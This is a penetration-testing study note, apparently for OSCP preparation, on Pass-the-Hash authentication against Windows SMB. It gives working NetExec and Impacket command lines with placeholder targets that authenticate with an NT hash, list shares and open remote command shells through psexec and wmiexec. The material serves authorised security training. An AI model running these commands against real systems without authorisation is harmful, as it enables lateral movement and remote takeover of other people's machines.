# Pass-the-Hash (PtH)

## Objective
Authenticate to an NTLM-capable service using an NTLM hash instead of knowing the plaintext password.

## Minimal theory
NTLM authentication can use the NT hash as credential material. A hash is not the plaintext password. PtH does not work against every protocol or configuration and is distinct from cracking.

## Prerequisites
- A valid NTLM hash obtained within scope.
- A target service that accepts NTLM.
- The account must have the required rights on the target.

## Execution

**Kali / Linux, NetExec**
```bash
# Authenticate to SMB using the NT hash.
nxc smb __TARGET_IP__ -u '__USERNAME__' -H '__NT_HASH__'
# Check accessible shares using the same hash.
nxc smb __TARGET_IP__ -u '__USERNAME__' -H '__NT_HASH__' --shares
```

**Alternative, Impacket**
```bash
# Use the NT hash for SMB authentication and open a remote command shell if privileges permit.
impacket-psexec '__DOMAIN_FQDN__/__USERNAME__'@__TARGET_IP__ -hashes ':__NT_HASH__'
# Alternative WMI-based remote execution.
impacket-wmiexec '__DOMAIN_FQDN__/__USERNAME__'@__TARGET_IP__ -hashes ':__NT_HASH__'
```

## Command breakdown
- `-H`: NetExec option for an NTLM hash.
- `--shares`: enumerate SMB shares.
- `-hashes`: Impacket LM:NT hash pair. Use an empty LM portion followed by the NT hash when only the NT hash is known.
- `impacket-psexec`: service-based remote execution; commonly requires local administrative rights.
- `impacket-wmiexec`: WMI-based remote execution; requires suitable remote-management permissions.

## Windows checks

**PowerShell**
```powershell
# Display the current identity and group/privilege context after access is obtained.
whoami /all
```

**CMD.exe**
```cmd
REM Display the current identity and group/privilege context after access is obtained.
whoami /all
```

## Verification and troubleshooting
A successful SMB authentication does not prove administrative access. Check shares and then test a permitted remote-management method. **STATUS_LOGON_FAILURE** can indicate a wrong hash, wrong account/domain or NTLM restrictions. Access denied during remote execution often means the account is not a local administrator or the chosen method is blocked.

## OSCP notes
Record whether the hash is an NT hash, where it came from and which service accepted it. Never place real hashes in public notes.

## References
- https://www.netexec.wiki/
- https://github.com/fortra/impacket
